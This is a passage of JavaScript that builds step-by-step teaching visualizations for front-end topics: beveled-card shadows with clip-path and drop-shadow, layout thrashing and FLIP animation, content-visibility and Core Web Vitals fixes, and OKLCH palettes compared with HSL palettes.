                    "<b>Conclusion.</b> Choose by the effect you need: <code>drop-shadow</code> for outlines, <code>clip-path</code> for cuts, <code>mask-image</code> for fades and <code>object-fit</code> for crops."],
            ]);
        },
    };

    VIZ["q33-clip-drop-shadow"] = {
        title: "Beveled Card Shadow: Self-Clipped box-shadow vs Parent filter: drop-shadow()",
        legend: [["lg-out", "shadow cut away"], ["lg-done", "shadow follows the bevel"], ["lg-act", "current step"]],
        options: [
            { value: "parent-filter", label: "Optimal: Parent filter: drop-shadow() + Child clip-path" },
            { value: "same-node", label: "Baseline Bug: clip-path + box-shadow on Same Element" },
        ],
        build(opt = "parent-filter") {
            /* Card outline as an SVG path: a rectangle, or with the 16px top-right bevel */
            const pic = (bevel, shadow, cap) => {
                const shape = (dx, dy, cls) =>
                    bevel
                        ? `<path d="M${240 + dx} ${40 + dy} H${484 + dx} L${520 + dx} ${76 + dy} V${130 + dy} H${240 + dx} Z" class="${cls}" stroke-width="2"/>`
                        : `<rect x="${240 + dx}" y="${40 + dy}" width="280" height="90" class="${cls}" stroke-width="2"/>`;
                return svgHTML(760, 170, (shadow ? shape(12, 14, "n-cmp") : "") + shape(0, 0, "n-idle") + capHTML(380, 22, cap) + capHTML(380, 90, "Active Telemetry Node"));
            };
            if (opt === "same-node") {
                const code = (marks) => codeHTML([".bevel-card-bug {", "    clip-path: polygon(0 0, calc(100% - 16px) 0,", "        100% 16px, 100% 100%, 0 100%);", "    box-shadow: 0 12px 24px rgb(0 0 0 / 0.6);", "}"], marks);
                return duo([
                    [code({}),
                        "One element gets both the bevel and the shadow."],
                    [pic(false, false, "background painted"),
                        "The browser first paints the card as a rectangle."],
                    [pic(false, true, "box-shadow painted outside the border box"),
                        "<code>box-shadow</code> is painted outside that rectangle, offset <code>12px</code> down with a blur."],
                    [code({ 1: "is-act", 2: "is-act" }),
                        "Then <code>clip-path</code> is applied to everything the element painted, including its shadow."],
                    [pic(true, false, "after clipping: no shadow left"),
                        "The polygon stays inside the card, so every shadow pixel outside is cut away."],
                    [codeHTML([".bevel-card-bug {", "    clip-path: polygon(/* same */);", "    filter: drop-shadow(0 12px 24px rgb(0 0 0 / 0.6));", "}"], { 2: "is-out" }),
                        "Switching to <code>drop-shadow()</code> on the same element does not help: the filter runs before the clip."],
                    [card("Order on one element", [["1. filter", "is-act"], ["2. clip-path", "is-out"], ["3. mask and opacity", ""]]),
                        "The order is fixed: <code>filter</code>, then clip, then mask and opacity. The clip always removes what the filter added outside."],
                    [codeHTML(['<div class="bevel-shadow-wrap">', '    <div class="bevel-card">...</div>', "</div>"], { 0: "is-done" }),
                        "<b>Conclusion.</b> An element's own <code>clip-path</code> cuts off its shadow. Put the shadow on a parent wrapper."],
                ]);
            }
            return duo([
                [codeHTML(['<div class="bevel-shadow-wrap">', '    <div class="bevel-card">Active Telemetry Node</div>', "</div>"], { 0: "is-act", 1: "is-act" }),
                    "Two elements share the work: the child has the shape, the parent has the shadow."],
                [pic(false, false, "child background: a rectangle"),
                    "The child paints its background as a normal rectangle."],
                [pic(true, false, "child clip-path cuts the corner"),
                    "<code>clip-path</code> removes the top-right triangle, leaving a <code>16px</code> bevel."],
                [codeHTML([".bevel-shadow-wrap {", "    filter: drop-shadow(0 10px 20px rgb(0 0 0 / 0.55));", "}"], { 1: "is-act" }),
                    "The parent has no clip. Its filter works on the finished picture of its child."],
                [card("What drop-shadow reads", [["opaque pixels: inside the polygon", "is-done"], ["transparent pixels: the cut corner", "is-cmp"]]),
                    "<code>drop-shadow()</code> builds the shadow from the alpha shape, so the cut corner casts nothing."],
                [pic(true, true, "shadow follows the diagonal edge"),
                    "The shadow is shifted <code>10px</code> down, blurred, and follows the bevel. The unclipped parent lets it show."],
                [card("Compare", [["box-shadow: follows the border box", "is-out"], ["drop-shadow on a parent: follows the visible shape", "is-done"]]),
                    "A <code>box-shadow</code> would still be rectangular. Only the alpha-based shadow matches the shape."],
                [pic(true, true, "bevel and shadow together"),
                    "<b>Conclusion.</b> Keep <code>clip-path</code> on the child and <code>filter: drop-shadow()</code> on the parent."],
            ]);
        },
    };

    VIZ["t34-flip-and-thrashing"] = {
        title: "Layout Thrash Avoidance & FLIP (First, Last, Invert, Play)",
        legend: [["lg-act", "current step"], ["lg-done", "cheap: batched read / compositor"], ["lg-out", "forced synchronous layout"]],
        build() {
            const loop = ["const w = box.offsetWidth;          // read", "card.style.width = w * 0.5 + 'px';  // write", "// next card: read again ..."];
            const board = (title, boxes) => layoutStageSVG(760, 134, title, boxes);
            const at = (x, label, state) => ({ x, y: 38, w: 170, h: 64, label, state });
            return trace([
                {
                    stage: rowHTML("normal frame", [{ t: "JS writes styles", c: "is-act" }, { t: "1 Layout" }, { t: "Paint" }]),
                    note: "The browser normally collects all style writes and runs <b>one</b> Layout at the end of the frame, right before Paint.",
                },
                {
                    stage: stackHTML(codeHTML(loop, { 0: "is-done", 1: "is-act" }), rowHTML("layout", [{ t: "dirty", c: "is-cmp" }])),
                    note: "The first read is cheap because layout is clean. Then <code>card.style.width</code> is written, so layout is now <b>dirty</b>.",
                },
                {
                    stage: stackHTML(codeHTML(loop, { 0: "is-out", 2: "is-act" }), factRow("layout", [{ t: "forced to run now, inside JS", c: "is-bad" }])),
                    note: "The next <code>offsetWidth</code> must be exact, so the browser runs Style and Layout <b>synchronously</b>, in the middle of your loop.",
                },
                {
                    stage: factRow("200 cards", [{ t: "200 forced layouts", c: "is-bad" }, { t: "~190ms frozen", c: "is-bad" }]),
                    note: "Read, write, read, write over <code>200</code> cards forces about one layout per card. This is <b>layout thrashing</b>.",
                },
                {
                    stage: stackHTML(codeHTML(["const target = box.offsetWidth * 0.5 + 'px'; // read once", "for (const card of cards)", "  card.style.width = target;                 // writes only"], { 0: "is-done", 2: "is-done" }), factRow("200 cards", [{ t: "1 layout at frame end", c: "is-done" }, { t: "~1.4ms", c: "is-done" }])),
                    note: "The fix is to batch: <b>read first</b>, then write. Nothing reads after a write, so only one deferred layout runs.",
                },
                {
                    stage: board("FLIP 1. FIRST: card.getBoundingClientRect() -> (x: 20, y: 40)", [at(40, "card @ (20, 40)", "n-act")]),
                    note: "Now animate a move with <b>FLIP</b>. <b>First:</b> measure the start box <code>(20, 40)</code> while layout is clean.",
                },
                {
                    stage: board("FLIP 2. LAST: move the card in the DOM, measure -> (x: 220, y: 40)", [at(40, "(old spot)", "n-idle"), at(440, "card @ (220, 40)", "n-act")]),
                    note: "<b>Last:</b> change the DOM to the final state and measure again: <code>(220, 40)</code>. The difference is <code>dx = 20 - 220 = -200px</code>.",
                },
                {
                    stage: board("FLIP 3. INVERT: translate(-200px, 0) before the next paint", [at(40, "looks like start", "n-act"), at(440, "real layout box", "n-idle")]),
                    note: "<b>Invert:</b> apply <code>translate(-200px, 0)</code> with no transition. The user still sees the card at the start, although layout is already final.",
                },
                {
                    stage: board("FLIP 4. PLAY: animate translate back to 0 on the compositor", [at(240, "gliding...", "n-done"), at(440, "target (0, 0)", "n-done")]),
                    note: "<b>Play:</b> animate the transform from <code>-200px</code> to <code>0</code>. Transform changes need no Layout, so there are no reflows during the motion.",
                },
                {
                    stage: stackHTML(factRow("thrash fix", [{ t: "read all, then write all", c: "is-done" }]), factRow("move fix", [{ t: "2 measurements at t = 0", c: "is-done" }, { t: "0 layouts while moving", c: "is-done" }])),
                    note: "<b>Conclusion.</b> Do not mix layout reads and writes in a loop. To move an element, use FLIP: measure twice, then animate only <code>transform</code>.",
                },
            ]);
        },
    };

    VIZ["q34-layout-thrash-flip"] = {
        title: "DOM Loop Performance: Interleaved Read/Write Thrashing vs Batched Passes",
        legend: [["lg-out", "forced synchronous reflow!"], ["lg-done", "0 forced reflows"], ["lg-act", "current step"]],
        options: [
            { value: "batched", label: "Optimal: Read-All Pass -> Write-All Pass (0 Thrash)" },
            { value: "thrash", label: "Baseline: Interleaved offsetHeight + style.minHeight Loop" },
        ],
        build(opt = "batched") {
            const rows = ["r0", "r1", "r2", "...", "r149"];
            const dom = (marks, tags, layout, bad) =>
                stackHTML(rowHTML("row pairs", []), cellsHTML(rows, marks, tags), factRow("layout", [{ t: layout, c: bad ? "is-bad" : "is-done" }]));
            if (opt === "thrash") {
                const loop = ["for (const row of rows) {", "  const h = row.firstElementChild.offsetHeight; // read", "  row.lastElementChild.style.minHeight = h + 'px'; // write", "}"];
                return trace([
                    {
                        stage: stackHTML(codeHTML(loop), dom({}, {}, "clean", false)),
                        note: "A click handler equalizes <code>150</code> row pairs. It reads one height and writes one style in the same loop.",
                    },
                    {
                        stage: stackHTML(codeHTML(loop, { 1: "is-act" }), dom({ 0: "is-active" }, { 0: "read" }, "clean", false)),
                        note: "Row 0: the read of <code>offsetHeight</code> is cheap because nothing has changed yet.",
                    },
                    {
                        stage: stackHTML(codeHTML(loop, { 2: "is-act" }), dom({ 0: "is-active" }, { 0: "write" }, "dirty", true)),
                        note: "Row 0: writing <code>style.minHeight</code> makes the layout <b>dirty</b>.",
                    },
                    {
                        stage: stackHTML(codeHTML(loop, { 1: "is-out" }), dom({ 0: "is-done", 1: "is-out" }, { 1: "reflow!" }, "recomputed now", true)),
                        note: "Row 1: the read needs a correct height, so the browser must run layout <b>right now</b>. This is the first forced reflow.",
                    },
                    {
                        stage: stackHTML(codeHTML(loop, { 2: "is-act" }), dom({ 0: "is-done", 1: "is-active" }, { 1: "write" }, "dirty again", true)),
                        note: "Row 1 writes its style and the layout is dirty again. The work just done is thrown away.",
                    },
                    {
                        stage: stackHTML(codeHTML(loop, { 1: "is-out" }), dom({ 0: "is-done", 1: "is-done", 2: "is-out" }, { 2: "reflow!" }, "recomputed again", true)),
                        note: "Row 2 forces another reflow. Every following row repeats the same pair: <b>write dirties, read forces</b>.",
                    },
                    {
                        stage: dom({ 0: "is-done", 1: "is-out", 2: "is-out", 3: "is-out", 4: "is-out" }, { 4: "reflow!" }, "149 forced reflows", true),
                        note: "By row 149 the loop has forced <code>149</code> synchronous reflows (all rows except the first).",
                    },
                    {
                        stage: factRow("DevTools", [{ t: "149 'Forced reflow' warnings", c: "is-bad" }, { t: "180ms long task", c: "is-bad" }]),
                        note: "The main thread is blocked for <code>180ms</code>. That is almost the whole <code>200ms</code> budget for a good INP.",
                    },
                    {
                        stage: factRow("fix", [{ t: "read all first", c: "is-done" }, { t: "then write all", c: "is-done" }, { t: "or CSS Grid", c: "is-done" }]),
                        note: "<b>Conclusion.</b> Never mix geometry reads such as <code>offsetHeight</code> with style writes in one loop: each write makes the next read expensive.",
                    },
                ]);
            }
            const read = "const heights = rows.map(r => r.firstElementChild.offsetHeight);";
            const write = "rows.forEach((r, i) => r.lastElementChild.style.minHeight = heights[i] + 'px');";
            return trace([
                {
                    stage: stackHTML(codeHTML([read, write]), dom({}, {}, "clean", false)),
                    note: "Same job, same <code>150</code> row pairs, but split into two passes: one that only reads, one that only writes.",
                },
                {
                    stage: stackHTML(codeHTML([read, write], { 0: "is-act" }), dom({ 0: "is-active" }, { 0: "read" }, "clean", false)),
                    note: "Pass 1, row 0: read the height and keep it in the <code>heights</code> array. No style is touched.",
                },
                {
                    stage: stackHTML(codeHTML([read, write], { 0: "is-act" }), dom({ 0: "is-done", 1: "is-active" }, { 1: "read" }, "clean", false)),
                    note: "Pass 1, row 1: layout is <b>still clean</b>, so this read is answered from the existing geometry.",
                },
                {
                    stage: stackHTML(codeHTML([read, write], { 0: "is-done" }), dom({ 0: "is-done", 1: "is-done", 2: "is-done", 3: "is-done", 4: "is-done" }, {}, "clean, 0 forced reflows", false)),
                    note: "Pass 1 ends: <code>150</code> heights collected and <code>0</code> forced reflows.",
                },
                {
                    stage: stackHTML(codeHTML([read, write], { 0: "is-done", 1: "is-act" }), dom({ 0: "is-active" }, { 0: "write" }, "dirty (nobody reads it)", false)),
                    note: "Pass 2, row 0: write <code>minHeight</code>. Layout is dirty, but that costs nothing until somebody asks for geometry.",
                },
                {
                    stage: stackHTML(codeHTML([read, write], { 0: "is-done", 1: "is-act" }), dom({ 0: "is-done", 1: "is-done", 2: "is-done", 3: "is-done", 4: "is-active" }, { 4: "write" }, "still just dirty", false)),
                    note: "Pass 2 writes all the other rows. The browser simply collects the changes.",
                },
                {
                    stage: factRow("end of frame", [{ t: "1 deferred Layout", c: "is-done" }, { t: "then Paint", c: "is-done" }, { t: "~1.4ms total", c: "is-done" }]),
                    note: "One normal layout runs before Paint. The work drops from <code>180ms</code> to about <code>1.4ms</code>.",
                },
                {
                    stage: codeHTML([".row-pair {", "  display: grid;", "  grid-template-columns: repeat(2, minmax(0, 1fr));", "  align-items: stretch;", "}"], { 1: "is-done", 3: "is-done" }),
                    note: "Better still: put each pair in one Grid row. Cells stretch to the same height and the JavaScript can be deleted.",
                },
                {
                    stage: factRow("rule", [{ t: "CSS first", c: "is-done" }, { t: "if JS must measure: read all, then write all", c: "is-done" }]),
                    note: "<b>Conclusion.</b> Let CSS Grid equalize sibling heights. When JavaScript must measure, keep the read pass and the write pass strictly apart.",
                },
            ]);
        },
    };

    VIZ["t35-containment-cwv"] = {
        title: "content-visibility: auto & Core Web Vitals (LCP, CLS, INP)",
        legend: [["lg-done", "rendered"], ["lg-cmp", "skipped by content-visibility: auto"], ["lg-act", "just became relevant"]],
        build() {
            const ch = ["Ch 1", "Ch 2", "Ch 3", "Ch 4", "Ch 42"];
            const view = (marks, tags) => stackHTML(rowHTML("chapters", []), cellsHTML(ch, marks, tags));
            const start = view({ 0: "is-done", 1: "is-done", 2: "is-cmp", 3: "is-cmp", 4: "is-cmp" }, { 0: "shown", 1: "shown", 2: "480px", 3: "480px", 4: "480px" });
            const css = [".api-chapter:nth-child(n + 3) {", "  content-visibility: auto;", "  contain-intrinsic-size: auto 480px;", "}"];
            return trace([
                {
                    stage: stackHTML(view({ 0: "is-done", 1: "is-done", 2: "is-done", 3: "is-done", 4: "is-done" }, {}), factRow("initial render", [{ t: "all 50 chapters", c: "is-bad" }, { t: "390ms", c: "is-bad" }])),
                    note: "A page with 50 chapters. By default the browser styles, lays out and paints <b>all</b> of them, although only two fit on screen.",
                },
                {
                    stage: codeHTML(css, { 1: "is-act" }),
                    note: "<code>content-visibility: auto</code> on the chapters below the fold lets the browser skip their layout and paint until they come near the screen.",
                },
                {
                    stage: stackHTML(codeHTML(css, { 2: "is-act" }), start),
                    note: "A skipped chapter would be 0px tall, so <code>contain-intrinsic-size: auto 480px</code> reserves an estimated height and the scrollbar stays believable.",
                },
                {
                    stage: stackHTML(start, factRow("initial render", [{ t: "2 chapters + placeholders", c: "is-done" }, { t: "~45ms", c: "is-done" }])),
                    note: "First load renders only chapters 1 and 2. Rendering work falls from about <code>390ms</code> to <code>45ms</code>.",
                },
                {
                    stage: view({ 0: "is-done", 1: "is-done", 2: "is-active", 3: "is-cmp", 4: "is-cmp" }, { 2: "620px" }),
                    note: "The user scrolls near chapter 3, so it is rendered just in time. Its real height (here <code>620px</code>) replaces the estimate.",
                },
                {
                    stage: view({ 0: "is-cmp", 1: "is-cmp", 2: "is-cmp", 3: "is-active", 4: "is-cmp" }, { 2: "620px", 3: "shown" }),
                    note: "Now chapter 4 is on screen, and chapter 3 has left it and is skipped again. Thanks to <code>auto</code> it keeps its measured <code>620px</code>, so scrolling back causes no jump.",
                },
                {
                    stage: stackHTML(view({ 4: "is-active", 0: "is-cmp", 1: "is-cmp", 2: "is-cmp", 3: "is-cmp" }, { 4: "found" }), factRow("Ctrl+F", [{ t: "'Webhooks' in Ch 42", c: "is-act" }])),
                    note: "The skipped text is still in the DOM. <code>Ctrl+F</code> and <code>#webhooks</code> links find chapter 42 and render it, unlike a JavaScript virtual list.",
                },
                {
                    stage: factRow("do not use it on", [{ t: "above-the-fold sections", c: "is-bad" }, { t: "wrappers with overflowing menus", c: "is-bad" }]),
                    note: "Trade-off: visible sections must render anyway, and the containment it implies <b>clips</b> a tooltip or dropdown that sticks out of the section.",
                },
                {
                    stage: stackHTML(factRow("LCP <= 2.5s", [{ t: "<link>, not @import", c: "is-done" }, { t: "<img fetchpriority>", c: "is-done" }]), factRow("CLS <= 0.10", [{ t: "width / height", c: "is-done" }, { t: "reserved slots", c: "is-done" }]), factRow("INP <= 200ms", [{ t: "contain: content", c: "is-done" }])),
                    note: "Each Core Web Vital has its CSS habit: early discovery for LCP, reserved space for CLS, and containment so an update stays inside one card for INP.",
                },
                {
                    stage: factRow("result", [{ t: "less render work", c: "is-done" }, { t: "search and links still work", c: "is-done" }]),
                    note: "<b>Conclusion.</b> Use <code>content-visibility: auto</code> with <code>contain-intrinsic-size: auto &lt;length&gt;</code> on long below-the-fold content.",
                },
            ]);
        },
    };

    VIZ["q35-cwv-containment"] = {
        title: "Fixing 3 Core Web Vitals Problems: @import Waterfall, CSS Hero & Async Slot CLS",
        legend: [["lg-out", "slow or shifting"], ["lg-done", "fast and stable"], ["lg-act", "in progress"]],
        options: [
            { value: "fast", label: "Optimal: Parallel <link> + <img fetchpriority='high'> + Reserved Slot" },
            { value: "slow", label: "Baseline: @import + background-image Hero + 0px Promo Div" },
        ],
        build(opt = "fast") {
            const net = (a, b, c) => stackHTML(factRow("app.css", [a]), factRow("tokens.css", [b]), factRow("hero.avif", [c]));
            const page = (banner, state, top) =>
                layoutStageSVG(760, 196, "viewport", [
                    { x: 40, y: 34, w: 680, h: 36, label: banner, state },
                    { x: 40, y: top, w: 680, h: 60, label: "<main> article", state: state === "n-out" ? "n-out" : "n-idle" },
                ]);
            if (opt === "slow") {
                return trace([
                    {
                        stage: net({ t: "not started" }, { t: "unknown" }, { t: "unknown" }),
                        note: "The article has <code>LCP = 3.8s</code> and <code>CLS = 0.24</code>. Follow what the browser can discover, and when.",
                    },
                    {
                        stage: net({ t: "downloading", c: "is-act" }, { t: "unknown" }, { t: "unknown" }),
                        note: "The HTML names only <code>app.css</code>, so the preload scanner can start just that one file.",
                    },
                    {
                        stage: net({ t: "arrived", c: "is-done" }, { t: "starts only now", c: "is-bad" }, { t: "unknown" }),
                        note: "Inside it, the browser finds <code>@import</code>. <code>tokens.css</code> starts a whole round trip late: a <b>waterfall</b>.",
                    },
                    {
                        stage: net({ t: "arrived", c: "is-done" }, { t: "arrived", c: "is-done" }, { t: "starts only now", c: "is-bad" }),
                        note: "Only after the CSS is applied does <code>.hero</code> match, and only then is <code>background-image: url(hero.avif)</code> requested.",
                    },
                    {
                        stage: factRow("LCP", [{ t: "hero paints at 3.8s", c: "is-bad" }, { t: "target <= 2.5s", c: "is-act" }]),
                        note: "The largest element is the last one to arrive, so <code>LCP = 3.8s</code> fails.",
                    },
                    {
                        stage: page("#promo-banner: 0px tall", "n-idle", 74),
                        note: "Meanwhile the empty <code>#promo-banner</code> takes no space, and <code>&lt;main&gt;</code> sits at the top. The user starts reading.",
                    },
                    {
                        stage: page("banner arrives: 120px", "n-out", 130),
                        note: "At <code>900ms</code> the <code>120px</code> banner is injected and pushes <code>&lt;main&gt;</code> down under the reader's eyes.",
                    },
                    {
                        stage: factRow("score", [{ t: "LCP 3.8s: FAIL", c: "is-bad" }, { t: "CLS 0.24: FAIL (> 0.10)", c: "is-bad" }]),
                        note: "<b>Conclusion.</b> Assets hidden inside CSS are found late, and unsized content above the fold moves the page. Both fail Core Web Vitals.",
                    },
                ]);
            }
            return trace([
                {
                    stage: factRow("audit", [{ t: "@import", c: "is-bad" }, { t: "CSS background hero", c: "is-bad" }, { t: "0px promo slot", c: "is-bad" }]),
                    note: "Three problems to fix, starting at <code>LCP = 3.8s</code> and <code>CLS = 0.24</code>.",
                },
                {
                    stage: codeHTML(['<link rel="stylesheet" href="/tokens.css">', '<link rel="stylesheet" href="/app.css">'], { 0: "is-done", 1: "is-done" }),
                    note: "Fix 1: replace <code>@import</code> with two <code>&lt;link&gt;</code> tags, so both stylesheets are named in the HTML.",
                },
                {
                    stage: codeHTML(['<img src="/hero.avif" fetchpriority="high"', '     width="1600" height="680" alt="...">', "/* headline and image share one Grid cell */"], { 0: "is-done", 1: "is-done" }),
                    note: "Fix 2: make the hero a real <code>&lt;img fetchpriority=\"high\"&gt;</code> and lay the headline over it with a single-cell Grid.",
                },
                {
                    stage: net({ t: "downloading", c: "is-act" }, { t: "downloading", c: "is-act" }, { t: "downloading", c: "is-act" }),
                    note: "Now the preload scanner sees all three files in the HTML and requests them <b>in parallel</b> at the start.",
                },
                {
                    stage: factRow("LCP", [{ t: "hero paints by ~1.5s", c: "is-done" }, { t: "target <= 2.5s", c: "is-done" }]),
                    note: "No chain of round trips remains, so the hero paints early.",
                },
                {
                    stage: page("reserved slot: min-block-size 120px", "n-act", 130),
                    note: "Fix 3: <code>.promo-slot { min-block-size: 120px }</code> holds the space from the first paint, so <code>&lt;main&gt;</code> starts in its final position.",
                },
                {
                    stage: page("banner fills the slot", "n-done", 130),
                    note: "At <code>900ms</code> the banner appears inside the reserved box. <code>&lt;main&gt;</code> does not move by a single pixel.",
                },
                {
                    stage: factRow("score", [{ t: "LCP 1.5s: GOOD", c: "is-done" }, { t: "CLS 0.00: GOOD", c: "is-done" }]),
                    note: "<b>Conclusion.</b> Keep stylesheets and the LCP image visible in the HTML, and reserve space for anything that arrives late.",
                },
            ]);
        },
    };

    VIZ["t36-oklch-color-mix"] = {
        title: "Perceptual Color: Why HSL L=50% Misleads vs Uniform OKLCH L",
        legend: [["lg-out", "contrast failure"], ["lg-done", "uniform, readable"], ["lg-act", "current step"]],
        options: [
            { value: "oklch", label: "oklch(0.78 0.13 H) — Uniform Contrast Across All Hues" },
            { value: "hsl", label: "hsl(H 100% 50%) — Yellow 0.928 vs Blue 0.072 Luminance!" },
        ],
        build(opt = "oklch") {
            const names = ["yellow", "green", "red", "blue"];
            if (opt === "hsl") {
                const lum = (marks) => stackHTML(barsHTML([93, 72, 21, 7], marks), rowHTML("luminance %", names.map((n) => ({ t: n }))));
                return trace([
                    {
                        stage: rowHTML("same L = 50%", [{ t: "hsl(60 100% 50%)" }, { t: "hsl(120 100% 50%)" }, { t: "hsl(0 100% 50%)" }, { t: "hsl(240 100% 50%)" }]),
                        note: "Four colors with identical saturation and <code>L = 50%</code>. HSL says they are equally light. Are they?",
                    },
                    {
                        stage: lum({ 0: "is-act" }),
                        note: "Measure real relative luminance. Yellow reaches <code>0.928</code>, almost as bright as white.",
                    },
                    {
                        stage: lum({ 0: "is-act", 3: "is-out" }),
                        note: "Blue reaches only <code>0.072</code>. At the same <code>L</code>, yellow is <code>12.9x</code> more luminous than blue.",
                    },
                    {
                        stage: factRow("blue on #0f172a", [{ t: "hsl(240 100% 50%)", c: "is-act" }, { t: "2.1:1 FAIL", c: "is-bad" }]),
                        note: "Use one formula with a variable hue on a dark card: at <code>--hue: 240</code> the text is dark navy on dark navy.",
                    },
                    {
                        stage: factRow("yellow on #ffffff", [{ t: "hsl(60 100% 50%)", c: "is-act" }, { t: "1.07:1 FAIL", c: "is-bad" }]),
                        note: "On a white card the same formula fails at the other end: at <code>--hue: 60</code> the text is nearly invisible.",
                    },
                    {
                        stage: factRow("text needs", [{ t: "4.5:1 (AA)", c: "is-act" }, { t: "no single HSL L works for every hue", c: "is-bad" }]),
                        note: "Raising <code>L</code> helps blue and hurts yellow. A theme generator cannot rely on HSL lightness.",
                    },
                    {
                        stage: factRow("sRGB gradient", [{ t: "#06b6d4" }, { t: "rgb(125 123 153) grey", c: "is-bad" }, { t: "#f43f5e" }]),
                        note: "Mixing in sRGB has a related problem: halfway from cyan to rose the color is a dull grey.",
                    },
                    {
                        stage: factRow("verdict", [{ t: "HSL L is not perceived lightness", c: "is-bad" }, { t: "use oklch()", c: "is-done" }]),
                        note: "<b>Conclusion.</b> HSL lightness ignores human vision, so equal <code>L</code> values give very unequal contrast. Use <code>oklch()</code>.",
                    },
                ]);
            }
            const bars = (marks) => stackHTML(barsHTML([78, 78, 78, 78], marks), rowHTML("L %", [{ t: "amber 80" }, { t: "emerald 155" }, { t: "blue 240" }, { t: "violet 305" }]));
            const allDone = { 0: "is-done", 1: "is-done", 2: "is-done", 3: "is-done" };
            return trace([
                {
                    stage: rowHTML("oklch(L C H)", [{ t: "L = perceived lightness", c: "is-act" }, { t: "C = chroma" }, { t: "H = hue angle" }]),
                    note: "<code>oklch()</code> is built on a model of human vision. Its first number is the lightness <b>as people see it</b>.",
                },
                {
                    stage: bars({ 0: "is-act" }),
                    note: "Start with amber: <code>oklch(0.78 0.13 80)</code>.",
                },
                {
                    stage: bars(allDone),
                    note: "Rotate only the hue: <code>155</code>, <code>240</code>, <code>305</code>. Lightness stays <code>0.78</code> and the colors look equally light.",
                },
                {
                    stage: factRow("on #0f172a", [{ t: "all four similar contrast", c: "is-done" }]),
                    note: "So one dark-theme rule stays readable for every hue. Changing <code>--hue</code> does not break contrast the way HSL does.",
                },
                {
                    stage: codeHTML(["--_fg: light-dark(", "  oklch(0.36 0.13 var(--hue)),   /* light theme */", "  oklch(0.80 0.13 var(--hue))    /* dark theme  */", ");"], { 1: "is-act", 2: "is-act" }),
                    note: "<code>light-dark()</code> picks the first value in a light scheme and the second in a dark one (needs <code>color-scheme: light dark</code>).",
                },
                {
                    stage: stackHTML(factRow("source", [{ t: "--_fg", c: "is-act" }]), factRow("color-mix", [{ t: "14% fill", c: "is-done" }, { t: "32% border", c: "is-done" }])),
                    note: "<code>color-mix(in oklch, var(--_fg) 14%, transparent)</code> derives tints and borders. No <code>--r, --g, --b</code> triplets.",
                },
                {
                    stage: codeHTML([".btn:hover {", "  background: oklch(from var(--brand) calc(l + 0.08) c h);", "}"], { 1: "is-done" }),
                    note: "Relative color syntax takes any <code>--brand</code> color apart and raises only its lightness for a hover state.",
                },
                {
                    stage: factRow("in oklch gradient", [{ t: "#06b6d4" }, { t: "vivid middle", c: "is-done" }, { t: "#f43f5e" }]),
                    note: "<code>linear-gradient(in oklch 90deg, ...)</code> travels around the hue wheel, so the middle keeps its chroma instead of turning grey.",
                },
                {
                    stage: factRow("one token", [{ t: "text", c: "is-done" }, { t: "fill", c: "is-done" }, { t: "border", c: "is-done" }, { t: "both themes", c: "is-done" }]),
                    note: "<b>Conclusion.</b> Build palettes in <code>oklch()</code>: fix lightness per theme, vary the hue, and derive the rest with <code>color-mix()</code>.",
                },
            ]);
        },
    };

    VIZ["q36-oklch-palette"] = {
        title: "Single-Token Status Pill Generator: HSL Failure vs OKLCH + light-dark()",
        legend: [["lg-out", "contrast failure"], ["lg-done", "passes WCAG AA"], ["lg-act", "current step"]],
        options: [
            { value: "oklch", label: "Optimal: light-dark(oklch(0.36...), oklch(0.80...)) + color-mix" },
            { value: "hsl", label: "Baseline: hsl(var(--hue) 85% 50%)" },
        ],
        build(opt = "oklch") {
            const tones = ["H 155", "H 80", "H 240", "H 305"];
            const pills = (marks, tags = {}) => stackHTML(rowHTML("status pills", []), cellsHTML(tones, marks, tags));
            if (opt === "hsl") {
                return trace([
                    {
                        stage: stackHTML(codeHTML([".pill-hsl { color: hsl(var(--hue) 85% 50%); }"], { 0: "is-act" }), pills({})),
                        note: "Four status pills share one rule. Each sets only <code>--hue</code>: success 155, warning 80, info 240, purple 305.",
                    },
                    {
                        stage: pills({ 0: "is-done", 1: "is-done" }, { 0: "11.4:1", 1: "12.4:1" }),
                        note: "On the dark page <code>#0f172a</code>, green and yellow text are very readable.",
                    },
                    {
                        stage: pills({ 0: "is-done", 1: "is-done", 2: "is-out", 3: "is-done" }, { 2: "2.0:1", 3: "4.8:1" }),
                        note: "Blue at <code>240</code> gets only <code>2.0:1</code> on the same dark page. It fails the <code>4.5:1</code> needed for text.",
                    },
                    {
                        stage: pills({ 0: "is-out", 1: "is-out", 2: "is-done", 3: "is-out" }, { 0: "1.6:1", 1: "1.4:1", 2: "9.0:1", 3: "3.7:1" }),
                        note: "Switch to a white page and the result flips: blue passes, while green, yellow and purple fail.",
                    },
                    {
                        stage: factRow("patch", [{ t: "4 hues x 2 themes", c: "is-act" }, { t: "8 hand-tuned values", c: "is-bad" }]),
                        note: "To fix it in HSL you tune each tone for each theme by hand. The single-token idea is lost.",
                    },
                    {
                        stage: codeHTML(["--info-r: 19; --info-g: 19; --info-b: 236;", "background: rgba(var(--info-r), var(--info-g), var(--info-b), 0.14);"], { 0: "is-out" }),
                        note: "The soft fill needs separate RGB triplets too, and it breaks when somebody passes a hex or named color.",
                    },
                    {
                        stage: factRow("cause", [{ t: "HSL L is not perceived lightness", c: "is-bad" }]),
                        note: "The root cause is the color space: at the same HSL <code>L</code>, hues differ hugely in luminance.",
                    },
                    {
                        stage: factRow("fix", [{ t: "oklch()", c: "is-done" }, { t: "light-dark()", c: "is-done" }, { t: "color-mix()", c: "is-done" }]),
                        note: "<b>Conclusion.</b> Do not rotate HSL hues at a fixed lightness for text badges. No single value passes in both themes.",
                    },
                ]);
            }
            const css = [".status-pill {", "  --_fg: light-dark(oklch(0.36 0.13 var(--hue)), oklch(0.80 0.13 var(--hue)));", "  color: var(--_fg);", "  background: color-mix(in oklch, var(--_fg) 14%, transparent);", "  border: 1px solid color-mix(in oklch, var(--_fg) 32%, transparent);", "}"];
            const all = { 0: "is-done", 1: "is-done", 2: "is-done", 3: "is-done" };
            return trace([
                {
                    stage: pills({}),
                    note: "Goal: four status tones from <b>one</b> rule, readable in light and dark themes.",
                },
                {
                    stage: stackHTML(codeHTML(['.status-pill[data-tone="info"] { --hue: 240; }'], { 0: "is-act" }), pills({ 2: "is-active" }, { 2: "info" })),
                    note: "The only input of a tone is its hue angle: <code>155</code>, <code>80</code>, <code>240</code> or <code>305</code>.",
                },
                {
                    stage: codeHTML(css, { 1: "is-act" }),
                    note: "The text color fixes the perceived lightness: <code>L = 0.36</code> for a light page, <code>L = 0.80</code> for a dark one.",
                },
                {
                    stage: stackHTML(codeHTML(css, { 3: "is-act" }), factRow("fill", [{ t: "14% of --_fg", c: "is-done" }])),
